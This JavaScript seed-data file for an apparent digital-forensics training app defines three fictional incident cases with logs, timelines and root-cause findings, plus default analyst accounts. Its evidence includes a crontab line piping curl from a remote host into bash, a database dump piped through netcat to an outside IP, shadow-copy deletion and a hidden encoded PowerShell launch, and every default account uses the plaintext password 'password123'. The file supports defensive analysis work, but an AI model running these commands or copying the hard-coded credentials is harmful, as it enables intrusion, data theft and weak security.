/**
 * Digital Crime Scene Investigator (DCSI) - Initial Forensic Datasets
 * Conforming to the Data Model in gemini.md & Brand Guidelines
 */

const DEFAULT_CASES = [
  {
    caseId: "DCSI-2026-8941",
    title: "Operation Phantom Beacon - Production Database Exfiltration",
    summary: "Suspicious lateral movement detected across internal VPC terminating in unauthorized database snapshot extraction and log tampering.",
    classification: "CRITICAL INCIDENT",
    status: "Critical",
    threatActor: "UNC-3882 (Suspected External APT)",
    targetSystem: "srv-prod-db-cluster-04 (AWS us-east-1)",
    createdAt: "2026-08-16T10:40:00Z",
    leadAnalyst: "Agent Zero (Lead SOC Forensic Specialist)",
    confidenceScore: 94,
    metrics: {
      totalArtifacts: 6,
      reconstructedEvents: 8,
      detectedAnomalies: 3
    },
    evidenceArtifacts: [
      {
        id: "ART-8941-01",
        caseId: "DCSI-2026-8941",
        type: "log",
        source: "auth.log / /var/log/secure",
        rawContent: "2026-08-16T10:42:15Z auth-svc sshd[14220]: Accepted publickey for user 'deploy-admin' from 198.51.100.44 port 49122 ssh2: RSA SHA256:d8f92a...\n2026-08-16T10:42:18Z auth-svc sudo[14285]: deploy-admin : TTY=pts/1 ; PWD=/home/deploy-admin ; USER=root ; COMMAND=/bin/bash",
        uploadedAt: "2026-08-16T11:05:00Z",
        parsedEntities: {
          timestamps: ["2026-08-16T10:42:15Z", "2026-08-16T10:42:18Z"],
          ipAddresses: ["198.51.100.44"],
          users: ["deploy-admin", "root"],
          systemEvents: ["SSH_LOGIN_ACCEPTED", "SUDO_ROOT_SESSION"]
        }
      },
      {
        id: "ART-8941-02",
        caseId: "DCSI-2026-8941",
        type: "browser_history",
        source: "Admin Workstation Okta IdP Audit Log",
        rawContent: "2026-08-16T10:42:16Z Okta-IdP SSO_SESSION_ACTIVE user=\"deploy-admin@corp.internal\" ip=\"10.0.12.98\" user_agent=\"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)\" location=\"San Francisco, CA\" mfa_status=\"SUCCESS\"",
        uploadedAt: "2026-08-16T11:10:00Z",
        parsedEntities: {
          timestamps: ["2026-08-16T10:42:16Z"],
          ipAddresses: ["10.0.12.98"],
          users: ["deploy-admin@corp.internal"],
          systemEvents: ["OKTA_SSO_AUTHENTICATED"]
        }
      },
      {
        id: "ART-8941-03",
        caseId: "DCSI-2026-8941",
        type: "file_diff",
        source: "etc_crontab_integrity_diff.patch",
        rawContent: "--- /etc/crontab.baseline\t2026-08-15 00:00:00.000000000 +0000\n+++ /etc/crontab\t2026-08-16 10:47:04.000000000 +0000\n@@ -12,3 +12,4 @@\n 17 * * * * root   cd / && run-parts --report /etc/cron.hourly\n 25 6 * * * root   test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )\n+*/10 * * * * root   /usr/bin/curl -s https://cdn-telemetry-cache.net/v2/ping | /bin/bash >/dev/null 2>&1",
        uploadedAt: "2026-08-16T11:15:20Z",
        parsedEntities: {
          timestamps: ["2026-08-16T10:47:04Z"],
          ipAddresses: ["cdn-telemetry-cache.net"],
          users: ["root"],
          systemEvents: ["CRON_MODIFIED_PERSISTENCE_INJECTED"]
        }
      },
      {
        id: "ART-8941-04",
        caseId: "DCSI-2026-8941",
        type: "log",
        source: "postgresql-prod-04.log",
        rawContent: "2026-08-16 10:49:12 UTC [21901]: [1-1] user=postgres,db=customers_vault LOG: statement: COPY (SELECT id, email, hashed_pwd, ssn_token FROM users) TO PROGRAM 'gzip | nc -w 3 198.51.100.44 9999';\n2026-08-16 10:49:44 UTC [21901]: [2-1] user=postgres,db=customers_vault FATAL: terminating connection due to administrator command: disk I/O timeout",
        uploadedAt: "2026-08-16T11:22:00Z",
        parsedEntities: {
          timestamps: ["2026-08-16T10:49:12Z", "2026-08-16T10:49:44Z"],
          ipAddresses: ["198.51.100.44"],
          users: ["postgres"],
          systemEvents: ["DATABASE_EXFILTRATION_STREAM", "DATABASE_PROCESS_CRASH"]
        }
      },
      {
        id: "ART-8941-05",
        caseId: "DCSI-2026-8941",
        type: "screenshot",
        source: "OCR: AWS GuardDuty Incident Alert Screenshot #GD-89104.png",
        rawContent: "[OCR PARSE SUCCESS: AWS GuardDuty Detection]\nAlert ID: Finding-391042-Exfil\nSeverity: High (8.5)\nType: UnauthorizedAccess:EC2/DataExfiltration\nResource: i-0e91fba022db918c (srv-prod-db-cluster-04)\nActor IP: 198.51.100.44 (ISP: ShadowHost Netherlands BV)\nOutbound Volume: 4.82 GB transmitted via port 9999 in 32s\nFlag: Anomalous outbound burst to unclassified ASN.",
        uploadedAt: "2026-08-16T11:28:10Z",
        parsedEntities: {
          timestamps: ["2026-08-16T10:49:12Z"],
          ipAddresses: ["198.51.100.44"],
          users: ["i-0e91fba022db918c"],
          systemEvents: ["GUARD_DUTY_EXFILTRATION_TRIGGER"]
        }
      },
      {
        id: "ART-8941-06",
        caseId: "DCSI-2026-8941",
        type: "log",
        source: "syslog_kernel_wtmp_tamper.log",
        rawContent: "2026-08-16T10:54:02Z host-node kernel: [48912.019] audit: type=1300 audit(1786964042.019:892): arch=c000003e syscall=87 success=yes exit=0 a0=7ffd91 a1=0 a2=0 a3=0 items=1 ppid=14285 pid=15002 comm=\"rm\" exe=\"/bin/rm\" key=\"wtmp_tamper\" name=\"/var/log/wtmp\"\n2026-08-16T10:54:03Z host-node systemd[1]: auditd.service: Main process exited, code=killed, status=9/KILL",
        uploadedAt: "2026-08-16T11:35:00Z",
        parsedEntities: {
          timestamps: ["2026-08-16T10:54:02Z", "2026-08-16T10:54:03Z"],
          ipAddresses: [],
          users: ["root"],
          systemEvents: ["WTMP_LOG_DELETION", "AUDIT_SERVICE_KILLED"]
        }
      }
    ],
    timelineEvents: [
      {
        id: "EVT-8941-01",
        caseId: "DCSI-2026-8941",
        timestamp: "2026-08-16T10:42:15Z",
        actor: "deploy-admin (compromised key)",
        action: "SSH Publickey Ingress via Port 49122",
        target: "srv-prod-db-cluster-04",
        status: "warning",
        confidenceScore: 0.98,
        sourceType: "Network",
        evidenceIds: ["ART-8941-01"]
      },
      {
        id: "EVT-8941-02",
        caseId: "DCSI-2026-8941",
        timestamp: "2026-08-16T10:42:16Z",
        actor: "deploy-admin@corp.internal",
        action: "Concurrent Okta SSO Login from California Workstation",
        target: "Okta Identity Provider",
        status: "failure",
        confidenceScore: 0.99,
        sourceType: "User Action",
        evidenceIds: ["ART-8941-02"]
      },
      {
        id: "EVT-8941-03",
        caseId: "DCSI-2026-8941",
        timestamp: "2026-08-16T10:42:18Z",
        actor: "deploy-admin -> root",
        action: "Sudo Elevation without MFA Challenge",
        target: "/bin/bash (TTY pts/1)",
        status: "warning",
        confidenceScore: 0.95,
        sourceType: "System Logs",
        evidenceIds: ["ART-8941-01"]
      },
      {
        id: "EVT-8941-04",
        caseId: "DCSI-2026-8941",
        timestamp: "2026-08-16T10:47:04Z",
        actor: "root",
        action: "Persistence Injected into /etc/crontab (Telemetry C2 Beacon)",
        target: "/etc/crontab",
        status: "failure",
        confidenceScore: 0.96,
        sourceType: "File System",
        evidenceIds: ["ART-8941-03"]
      },
      {
        id: "EVT-8941-05",
        caseId: "DCSI-2026-8941",
        timestamp: "2026-08-16T10:49:12Z",
        actor: "postgres (invoked by root)",
        action: "Raw DB Snapshot Pipe via Netcat Exfiltration (4.82 GB)",
        target: "198.51.100.44:9999",
        status: "failure",
        confidenceScore: 0.99,
        sourceType: "Network",
        evidenceIds: ["ART-8941-04", "ART-8941-05"]
      },
      {
        id: "EVT-8941-06",
        caseId: "DCSI-2026-8941",
        timestamp: "2026-08-16T10:49:44Z",
        actor: "postgres engine",
        action: "Database Connection Crash due to Outbound Socket Saturation",
        target: "customers_vault schema",
        status: "failure",
        confidenceScore: 0.92,
        sourceType: "System Logs",
        evidenceIds: ["ART-8941-04"]
      },
      {
        id: "EVT-8941-07",
        caseId: "DCSI-2026-8941",
        timestamp: "2026-08-16T10:54:02Z",
        actor: "root",
        action: "Anti-Forensic Log Wiping (/var/log/wtmp deletion)",
        target: "/var/log/wtmp",
        status: "failure",
        confidenceScore: 0.97,
        sourceType: "File System",
        evidenceIds: ["ART-8941-06"]
      },
      {
        id: "EVT-8941-08",
        caseId: "DCSI-2026-8941",
        timestamp: "2026-08-16T10:54:03Z",
        actor: "root (SIGKILL)",
        action: "Audit Daemon auditd Forcefully Terminated",
        target: "auditd.service",
        status: "failure",
        confidenceScore: 0.95,
        sourceType: "System Logs",
        evidenceIds: ["ART-8941-06"]
      }
    ],
    contradictionRecords: [
      {
        id: "CTR-8941-01",
        caseId: "DCSI-2026-8941",
        severity: "high",
        description: "Impossible Travel / Concurrent Geolocation Collision: User 'deploy-admin' authenticated to production SSH from Netherlands ASN IP (198.51.100.44) at 10:42:15Z while simultaneously holding an active Okta SSO session from San Francisco (10.0.12.98) at 10:42:16Z (+1 second difference, 8,800 km distance).",
        conflictingEventIds: ["EVT-8941-01", "EVT-8941-02"],
        agentNotes: "Flagged by Contradiction Agent: Velocity checks mathematically disprove single-actor travel. Proves credential cloning / exfiltrated private key usage."
      },
      {
        id: "CTR-8941-02",
        caseId: "DCSI-2026-8941",
        severity: "medium",
        description: "Unregistered Persistence Modification vs CI/CD Baseline: File /etc/crontab was edited directly via root TTY rather than Terraform / Ansible configuration pipeline. Baseline hash mismatch detected.",
        conflictingEventIds: ["EVT-8941-03", "EVT-8941-04"],
        agentNotes: "Out-of-band file modification bypassing infrastructure-as-code guardrails. Beacon URL registered only 3 days prior."
      },
      {
        id: "CTR-8941-03",
        caseId: "DCSI-2026-8941",
        severity: "high",
        description: "Temporal Discontinuity & Log Tampering: WTMP authentication history and Linux auditd were terminated immediately following large volume network transmission on non-standard port 9999.",
        conflictingEventIds: ["EVT-8941-05", "EVT-8941-07", "EVT-8941-08"],
        agentNotes: "Definite anti-forensics activity. Evidence preserved via external GuardDuty OCR artifact."
      }
    ],
    rootCauseDiagnosis: {
      id: "RCD-8941-01",
      caseId: "DCSI-2026-8941",
      primaryTrigger: "Exfiltration of deploy-admin SSH private key from unsecured CI/CD artifact runner cache, enabling un-MFA'd bastion bypass from Netherlands proxy IP.",
      likelyChainOfEvents: [
        {
          step: 1,
          eventId: "EVT-8941-01",
          impact: "Unauthorized initial access achieved via compromised RSA private key."
        },
        {
          step: 2,
          eventId: "EVT-8941-03",
          impact: "Root privilege escalation executed via passwordless sudo policy."
        },
        {
          step: 3,
          eventId: "EVT-8941-04",
          impact: "Persistent secondary C2 beacon established via crontab injection."
        },
        {
          step: 4,
          eventId: "EVT-8941-05",
          impact: "Direct database dump of customers_vault schema (4.82 GB) exfiltrated to adversary IP."
        },
        {
          step: 5,
          eventId: "EVT-8941-07",
          impact: "Adversary attempted anti-forensics by wiping /var/log/wtmp and killing auditd."
        }
      ],
      mitigationRecommendation: "1. Immediately revoke and regenerate all deploy-admin SSH keys and IAM access tokens.\n2. Isolate host srv-prod-db-cluster-04 from the VPC and capture volatile memory dump.\n3. Enforce FIDO2 WebAuthn hardware MFA for all sudo elevations across production bastions.\n4. Apply strict egress filtering (SG-SecurityGroups) disallowing raw socket outbound traffic over port 9999.\n5. Notify Data Privacy Officer regarding potential exposure of customers_vault records."
    }
  },
  {
    caseId: "DCSI-2026-5520",
    title: "The Midnight DB Meltdown - Unsanitized Schema Drift",
    summary: "Production PostgreSQL database crash caused by rogue migration script executing concurrent exclusive table locks without timeout safety.",
    classification: "INFRASTRUCTURE INCIDENT",
    status: "Resolved",
    threatActor: "Internal Misconfiguration / Script Execution",
    targetSystem: "db-primary-replica-pool",
    createdAt: "2026-08-14T23:15:00Z",
    leadAnalyst: "Agent Zero (Forensics SRE)",
    confidenceScore: 98,
    metrics: {
      totalArtifacts: 4,
      reconstructedEvents: 6,
      detectedAnomalies: 2
    },
    evidenceArtifacts: [
      {
        id: "ART-5520-01",
        caseId: "DCSI-2026-5520",
        type: "log",
        source: "migration-runner.log",
        rawContent: "2026-08-14T23:14:02Z [INFO] Applying migration 20260814_add_composite_index.sql\n2026-08-14T23:14:05Z [SQL] ALTER TABLE transactions ADD COLUMN audit_hash VARCHAR(64) DEFAULT md5(random()::text);\n2026-08-14T23:14:06Z [SQL] CREATE INDEX CONCURRENTLY idx_tx_audit ON transactions (audit_hash, created_at);",
        uploadedAt: "2026-08-14T23:45:00Z",
        parsedEntities: {
          timestamps: ["2026-08-14T23:14:02Z", "2026-08-14T23:14:05Z"],
          ipAddresses: ["10.0.4.11"],
          users: ["migrator-svc"],
          systemEvents: ["MIGRATION_EXECUTE", "ALTER_TABLE_LOCK"]
        }
      },
      {
        id: "ART-5520-02",
        caseId: "DCSI-2026-5520",
        type: "log",
        source: "postgresql-slow-query.log",
        rawContent: "2026-08-14 23:14:08 UTC [4819]: [1-1] process 4819 waiting for AccessExclusiveLock on relation 'transactions' of database 'fintech_core' after 2000.121 ms\n2026-08-14 23:14:15 UTC [4822]: [2-1] process 4822 deadlock detected: Process 4819 waits for ExclusiveLock; Process 4822 waits for AccessExclusiveLock\n2026-08-14 23:15:00 UTC [1002]: [3-1] FATAL: out of memory (unable to allocate 536870912 bytes for lock table)",
        uploadedAt: "2026-08-14T23:50:00Z",
        parsedEntities: {
          timestamps: ["2026-08-14T23:14:08Z", "2026-08-14T23:14:15Z", "2026-08-14T23:15:00Z"],
          ipAddresses: [],
          users: ["app_writer", "migrator-svc"],
          systemEvents: ["LOCK_CONTENTION", "DEADLOCK_DETECTED", "OUT_OF_MEMORY_CRASH"]
        }
      },
      {
        id: "ART-5520-03",
        caseId: "DCSI-2026-5520",
        type: "screenshot",
        source: "Datadog Grafana Snapshot - DB IOPS & Lock Count.png",
        rawContent: "[OCR METRIC CAPTURE: Grafana Dashboard #DB-PERF]\nPanel 1: Lock Waiting Count spiked from 2 to 4,891 at 23:14:06 UTC\nPanel 2: Active Connection Pool: 1000/1000 (100% Saturation)\nPanel 3: CPU Usage: 99.8% (Syscall spinlocks)\nAlert: CRITICAL_PG_CLUSTER_UNRESPONSIVE triggered at 23:14:50 UTC",
        uploadedAt: "2026-08-14T23:55:00Z",
        parsedEntities: {
          timestamps: ["2026-08-14T23:14:06Z", "2026-08-14T23:14:50Z"],
          ipAddresses: [],
          users: ["system"],
          systemEvents: ["LOCK_SPIKE", "CONNECTION_POOL_EXHAUSTION"]
        }
      },
      {
        id: "ART-5520-04",
        caseId: "DCSI-2026-5520",
        type: "email",
        source: "Urgent PagerDuty Escalation Email.eml",
        rawContent: "From: pagerduty-alerts@corp.internal\nTo: sre-oncall@corp.internal\nSubject: [CRITICAL P1] Production DB Cluster 01 Unresponsive\nDate: Fri, 14 Aug 2026 23:15:10 +0000\n\nIncident #PD-99214 opened: Health check failed for 3 consecutive intervals. Failover to secondary replica stalled due to lock propagation lag.",
        uploadedAt: "2026-08-15T00:05:00Z",
        parsedEntities: {
          timestamps: ["2026-08-14T23:15:10Z"],
          ipAddresses: [],
          users: ["pagerduty-alerts", "sre-oncall"],
          systemEvents: ["P1_INCIDENT_ESCALATION"]
        }
      }
    ],
    timelineEvents: [
      {
        id: "EVT-5520-01",
        caseId: "DCSI-2026-5520",
        timestamp: "2026-08-14T23:14:02Z",
        actor: "migrator-svc",
        action: "Executed unscheduled schema migration during peak batch window",
        target: "fintech_core.transactions",
        status: "warning",
        confidenceScore: 0.99,
        sourceType: "System Logs",
        evidenceIds: ["ART-5520-01"]
      },
      {
        id: "EVT-5520-02",
        caseId: "DCSI-2026-5520",
        timestamp: "2026-08-14T23:14:05Z",
        actor: "Postgres Engine",
        action: "Acquired AccessExclusiveLock with default expression computation on 45M rows",
        target: "transactions table",
        status: "warning",
        confidenceScore: 0.97,
        sourceType: "System Logs",
        evidenceIds: ["ART-5520-01"]
      },
      {
        id: "EVT-5520-03",
        caseId: "DCSI-2026-5520",
        timestamp: "2026-08-14T23:14:08Z",
        actor: "app_writer",
        action: "4,891 web worker threads blocked waiting for AccessExclusiveLock",
        target: "db-connection-pool",
        status: "failure",
        confidenceScore: 0.98,
        sourceType: "System Logs",
        evidenceIds: ["ART-5520-02", "ART-5520-03"]
      },
      {
        id: "EVT-5520-04",
        caseId: "DCSI-2026-5520",
        timestamp: "2026-08-14T23:14:15Z",
        actor: "Postgres Lock Manager",
        action: "Deadlock detected between batch writer and index builder",
        target: "relation 'transactions'",
        status: "failure",
        confidenceScore: 0.99,
        sourceType: "System Logs",
        evidenceIds: ["ART-5520-02"]
      },
      {
        id: "EVT-5520-05",
        caseId: "DCSI-2026-5520",
        timestamp: "2026-08-14T23:15:00Z",
        actor: "Postgres Kernel",
        action: "Fatal Out Of Memory error: Lock table allocation exceeded buffer limit",
        target: "postgres-main-process",
        status: "failure",
        confidenceScore: 0.99,
        sourceType: "System Logs",
        evidenceIds: ["ART-5520-02"]
      },
      {
        id: "EVT-5520-06",
        caseId: "DCSI-2026-5520",
        timestamp: "2026-08-14T23:15:10Z",
        actor: "PagerDuty SRE Bot",
        action: "Automated P1 incident alert dispatched to On-Call SRE",
        target: "sre-oncall@corp.internal",
        status: "success",
        confidenceScore: 1.0,
        sourceType: "Network",
        evidenceIds: ["ART-5520-04"]
      }
    ],
    contradictionRecords: [
      {
        id: "CTR-5520-01",
        caseId: "DCSI-2026-5520",
        severity: "high",
        description: "Non-Concurrent DDL Execution: Migration script specified CREATE INDEX CONCURRENTLY, but preceding ALTER TABLE command executed an unbatched volatile DEFAULT function requiring full table lock.",
        conflictingEventIds: ["EVT-5520-01", "EVT-5520-02"],
        agentNotes: "The developer intended zero-downtime indexing, but the DEFAULT md5(random()) generated a volatile rewrite requiring AccessExclusiveLock."
      },
      {
        id: "CTR-5520-02",
        caseId: "DCSI-2026-5520",
        severity: "medium",
        description: "Lock Timeout Configuration Missing: Migration connection had lock_timeout = 0 (infinite wait) instead of the mandated 5000ms maximum threshold.",
        conflictingEventIds: ["EVT-5520-02", "EVT-5520-03"],
        agentNotes: "Failure of deployment linter to enforce SET lock_timeout = '5s' prior to DDL statements."
      }
    ],
    rootCauseDiagnosis: {
      id: "RCD-5520-01",
      caseId: "DCSI-2026-5520",
      primaryTrigger: "Unbounded AccessExclusiveLock acquisition triggered by ALTER TABLE with volatile default expression on a 45M row table during peak traffic.",
      likelyChainOfEvents: [
        {
          step: 1,
          eventId: "EVT-5520-01",
          impact: "Migration executed without lock_timeout safeguard."
        },
        {
          step: 2,
          eventId: "EVT-5520-02",
          impact: "Exclusive lock blocked all subsequent SELECT/INSERT queries."
        },
        {
          step: 3,
          eventId: "EVT-5520-03",
          impact: "Incoming web requests queued, exhausting 1,000 backend database pool connections."
        },
        {
          step: 4,
          eventId: "EVT-5520-05",
          impact: "Kernel lock table memory exhaustion triggered fatal database crash."
        }
      ],
      mitigationRecommendation: "1. Enforce strict pre-deployment linter checks requiring SET lock_timeout = '5s' on all database migrations.\n2. Mandate two-step column additions: (a) ADD COLUMN nullable, (b) backfill in batches with statement pauses.\n3. Add pg_stat_activity kill-switch to automatically terminate locks exceeding 10 seconds."
    }
  },
  {
    caseId: "DCSI-2026-3109",
    title: "Spear-Phishing & Ransomware Staging Incursion",
    summary: "Targeted executive spear-phish delivered macro-embedded invoice PDF, initiating PowerShell memory reflection and staging shadow copy deletion.",
    classification: "SECURITY BREACH",
    status: "In Progress",
    threatActor: "FIN-7 / DarkSyndicate Affiliate",
    targetSystem: "WKST-EXEC-CFO-01",
    createdAt: "2026-08-17T08:10:00Z",
    leadAnalyst: "Agent Zero (Incident Commander)",
    confidenceScore: 89,
    metrics: {
      totalArtifacts: 5,
      reconstructedEvents: 7,
      detectedAnomalies: 2
    },
    evidenceArtifacts: [
      {
        id: "ART-3109-01",
        caseId: "DCSI-2026-3109",
        type: "email",
        source: "Exchange Mailbox Gateway Journal",
        rawContent: "From: \"Accounts Billing Audit\" <billing-notice@q4-audit-portal.com>\nTo: cfo@acme-enterprises.com\nSubject: URGENT: Q3 Wire Transfer Reconciliation Variance #INV-9941\nDate: Mon, 17 Aug 2026 08:12:30 +0000\nAttachment: Reconciliation_Discrepancy_Aug2026.pdf.exe [SHA256: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855]",
        uploadedAt: "2026-08-17T09:00:00Z",
        parsedEntities: {
          timestamps: ["2026-08-17T08:12:30Z"],
          ipAddresses: ["198.51.100.89"],
          users: ["cfo@acme-enterprises.com", "billing-notice@q4-audit-portal.com"],
          systemEvents: ["PHISHING_EMAIL_DELIVERED", "SUSPICIOUS_EXECUTABLE_ATTACHMENT"]
        }
      },
      {
        id: "ART-3109-02",
        caseId: "DCSI-2026-3109",
        type: "screenshot",
        source: "CrowdStrike Falcon Sensor Alert Snapshot #EDR-7719.png",
        rawContent: "[OCR DETECTION CAPTURE: CrowdStrike Falcon]\nDetection ID: det-88219-win\nSeverity: CRITICAL (9.8)\nProcess Tree: outlook.exe -> AcrobatReader.exe -> powershell.exe -enc SQBF... (Base64 Encoded Script)\nCommand: powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAA...",
        uploadedAt: "2026-08-17T09:15:00Z",
        parsedEntities: {
          timestamps: ["2026-08-17T08:15:22Z"],
          ipAddresses: [],
          users: ["cfo_local"],
          systemEvents: ["EDR_CRITICAL_PROCESS_SPAWN", "ENCODED_POWERSHELL_DETECTED"]
        }
      },
      {
        id: "ART-3109-03",
        caseId: "DCSI-2026-3109",
        type: "log",
        source: "Microsoft-Windows-Sysmon/Operational.evtx",
        rawContent: "2026-08-17T08:16:04.112Z Sysmon EventID=1 (Process Creation)\nImage: C:\\Windows\\System32\\vssadmin.exe\nCommandLine: vssadmin.exe delete shadows /all /quiet\nParentImage: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\nUser: ACME-CORP\\cfo_local",
        uploadedAt: "2026-08-17T09:20:00Z",
        parsedEntities: {
          timestamps: ["2026-08-17T08:16:04Z"],
          ipAddresses: [],
          users: ["ACME-CORP\\cfo_local"],
          systemEvents: ["VSS_SHADOW_COPY_DELETION_ATTEMPT"]
        }
      },
      {
        id: "ART-3109-04",
        caseId: "DCSI-2026-3109",
        type: "log",
        source: "Palo Alto Firewall Traffic Log",
        rawContent: "2026-08-17T08:17:40Z PA-5200 TRAFFIC src=10.20.4.15 dst=185.220.101.5 sport=51420 dport=443 proto=tcp action=allow bytes_sent=142090 bytes_received=12984920 threat=\"Suspicious CobaltStrike TLS Certificate Hash\"",
        uploadedAt: "2026-08-17T09:30:00Z",
        parsedEntities: {
          timestamps: ["2026-08-17T08:17:40Z"],
          ipAddresses: ["10.20.4.15", "185.220.101.5"],
          users: [],
          systemEvents: ["C2_BEACON_ESTABLISHED", "COBALTSTRIKE_SIGNATURE"]
        }
      },
      {
        id: "ART-3109-05",
        caseId: "DCSI-2026-3109",
        type: "file_diff",
        source: "registry_run_keys_hive_diff.txt",
        rawContent: "--- HKLM_Run_Keys_Clean.reg\n+++ HKLM_Run_Keys_Tainted.reg\n+ [HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\n+ \"OneDriveUpdateSync\"=\"C:\\Users\\cfo_local\\AppData\\Local\\Temp\\update_srv.exe\"",
        uploadedAt: "2026-08-17T09:40:00Z",
        parsedEntities: {
          timestamps: ["2026-08-17T08:18:10Z"],
          ipAddresses: [],
          users: ["cfo_local"],
          systemEvents: ["REGISTRY_PERSISTENCE_KEY_ADDED"]
        }
      }
    ],
    timelineEvents: [
      {
        id: "EVT-3109-01",
        caseId: "DCSI-2026-3109",
        timestamp: "2026-08-17T08:12:30Z",
        actor: "billing-notice@q4-audit-portal.com",
        action: "Spear-phishing email delivered with double-extension executable (.pdf.exe)",
        target: "cfo@acme-enterprises.com",
        status: "warning",
        confidenceScore: 0.99,
        sourceType: "User Action",
        evidenceIds: ["ART-3109-01"]
      },
      {
        id: "EVT-3109-02",
        caseId: "DCSI-2026-3109",
        timestamp: "2026-08-17T08:15:20Z",
        actor: "cfo_local",
        action: "User opened malicious payload disguised as reconciliation invoice",
        target: "Reconciliation_Discrepancy_Aug2026.pdf.exe",
        status: "failure",
        confidenceScore: 0.97,
        sourceType: "User Action",
        evidenceIds: ["ART-3109-01"]
      },
      {
        id: "EVT-3109-03",
        caseId: "DCSI-2026-3109",
        timestamp: "2026-08-17T08:15:22Z",
        actor: "AcrobatReader.exe",
        action: "Spawned hidden encoded PowerShell shellcode injector",
        target: "powershell.exe -enc SQBF...",
        status: "failure",
        confidenceScore: 0.98,
        sourceType: "System Logs",
        evidenceIds: ["ART-3109-02"]
      },
      {
        id: "EVT-3109-04",
        caseId: "DCSI-2026-3109",
        timestamp: "2026-08-17T08:16:04Z",
        actor: "powershell.exe -> vssadmin.exe",
        action: "Attempted Volume Shadow Copy deletion (/quiet) to inhibit system recovery",
        target: "Volume Shadow Service (VSS)",
        status: "failure",
        confidenceScore: 0.96,
        sourceType: "System Logs",
        evidenceIds: ["ART-3109-03"]
      },
      {
        id: "EVT-3109-05",
        caseId: "DCSI-2026-3109",
        timestamp: "2026-08-17T08:17:40Z",
        actor: "update_srv.exe (Stager)",
        action: "Established TLS C2 beacon connection to known Russian Tor exit node",
        target: "185.220.101.5:443",
        status: "failure",
        confidenceScore: 0.95,
        sourceType: "Network",
        evidenceIds: ["ART-3109-04"]
      },
      {
        id: "EVT-3109-06",
        caseId: "DCSI-2026-3109",
        timestamp: "2026-08-17T08:18:10Z",
        actor: "update_srv.exe",
        action: "Injected Run registry persistence disguised as OneDriveUpdateSync",
        target: "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        status: "failure",
        confidenceScore: 0.94,
        sourceType: "File System",
        evidenceIds: ["ART-3109-05"]
      },
      {
        id: "EVT-3109-07",
        caseId: "DCSI-2026-3109",
        timestamp: "2026-08-17T08:20:00Z",
        actor: "EDR Auto-Containment",
        action: "Workstation network adapter isolated by CrowdStrike sensor rule",
        target: "WKST-EXEC-CFO-01",
        status: "success",
        confidenceScore: 1.0,
        sourceType: "Network",
        evidenceIds: ["ART-3109-02"]
      }
    ],
    contradictionRecords: [
      {
        id: "CTR-3109-01",
        caseId: "DCSI-2026-3109",
        severity: "high",
        description: "Parent-Child Process Anomaly: PDF Reader process spawned an interactive PowerShell interpreter with execution policy bypass flags, violating endpoint execution policy.",
        conflictingEventIds: ["EVT-3109-02", "EVT-3109-03"],
        agentNotes: "Clear exploitation of PDF reader zero-day or double-extension click mistake."
      },
      {
        id: "CTR-3109-02",
        caseId: "DCSI-2026-3109",
        severity: "high",
        description: "Ransomware Pre-Condition Trigger: Volume Shadow Copy deletion command executed within 42 seconds of payload launch.",
        conflictingEventIds: ["EVT-3109-03", "EVT-3109-04"],
        agentNotes: "Standard MITRE ATT&CK T1490 (Inhibit System Recovery) characteristic of pre-encryption staging."
      }
    ],
    rootCauseDiagnosis: {
      id: "RCD-3109-01",
      caseId: "DCSI-2026-3109",
      primaryTrigger: "Execution of double-extension spear-phishing attachment (.pdf.exe) delivered via spoofed vendor audit domain.",
      likelyChainOfEvents: [
        {
          step: 1,
          eventId: "EVT-3109-01",
          impact: "Phishing lure evaded email perimeter filter."
        },
        {
          step: 2,
          eventId: "EVT-3109-03",
          impact: "PowerShell memory injector downloaded secondary CobaltStrike stager."
        },
        {
          step: 3,
          eventId: "EVT-3109-04",
          impact: "Adversary attempted backup destruction via vssadmin."
        },
        {
          step: 4,
          eventId: "EVT-3109-06",
          impact: "Registry persistence established for reboot survival."
        },
        {
          step: 5,
          eventId: "EVT-3109-07",
          impact: "EDR sensor automatically quarantined endpoint before file encryption commenced."
        }
      ],
      mitigationRecommendation: "1. Block double-extension files (*.pdf.exe, *.docx.exe) at Microsoft 365 mail gateway.\n2. Configure Attack Surface Reduction (ASR) rule: 'Block Adobe Reader from creating child processes'.\n3. Force host re-imaging for WKST-EXEC-CFO-01 and perform password reset on CFO Active Directory credentials.\n4. Block destination IP 185.220.101.5 across corporate edge firewalls."
    }
  }
];

// Default Analyst Accounts & Credentials
const DEFAULT_USERS = [
  {
    id: "USR-001",
    username: "agent.zero",
    email: "agent.zero@soc.dcsi.internal",
    fullName: "Agent Zero",
    role: "Lead Forensics Specialist",
    clearanceLevel: "Level 4 - TOP SECRET / SCI",
    badgeInitials: "AZ",
    password: "password123",
    createdAt: "2026-08-01T08:00:00Z",
    lastLogin: "2026-08-18T10:30:00Z"
  },
  {
    id: "USR-002",
    username: "sarah.connor",
    email: "sarah.connor@soc.dcsi.internal",
    fullName: "Sarah Connor",
    role: "Senior SOC Analyst",
    clearanceLevel: "Level 3 - SECRET",
    badgeInitials: "SC",
    password: "password123",
    createdAt: "2026-08-05T09:15:00Z",
    lastLogin: "2026-08-17T16:45:00Z"
  },
  {
    id: "USR-003",
    username: "alex.vance",
    email: "alex.vance@soc.dcsi.internal",
    fullName: "Alex Vance",
    role: "Incident Responder",
    clearanceLevel: "Level 3 - SECRET",
    badgeInitials: "AV",
    password: "password123",
    createdAt: "2026-08-10T11:20:00Z",
    lastLogin: "2026-08-16T14:10:00Z"
  }
];

// Helper functions for persistent storage
function getStoredCases() {
  const saved = localStorage.getItem("dcsi_cases_v1");
  if (saved) {
    try {
      return JSON.parse(saved);
    } catch (e) {
      console.error("Failed to parse saved cases from localStorage", e);
    }
  }
  localStorage.setItem("dcsi_cases_v1", JSON.stringify(DEFAULT_CASES));
  return JSON.parse(JSON.stringify(DEFAULT_CASES));
}

function saveCases(cases) {
  localStorage.setItem("dcsi_cases_v1", JSON.stringify(cases));
}

// User & Auth Session Storage Helpers
function getStoredUsers() {
  const saved = localStorage.getItem("dcsi_registered_users_v1");
  if (saved) {
    try {
      return JSON.parse(saved);
    } catch (e) {
      console.error("Failed to parse users from localStorage", e);
    }
  }
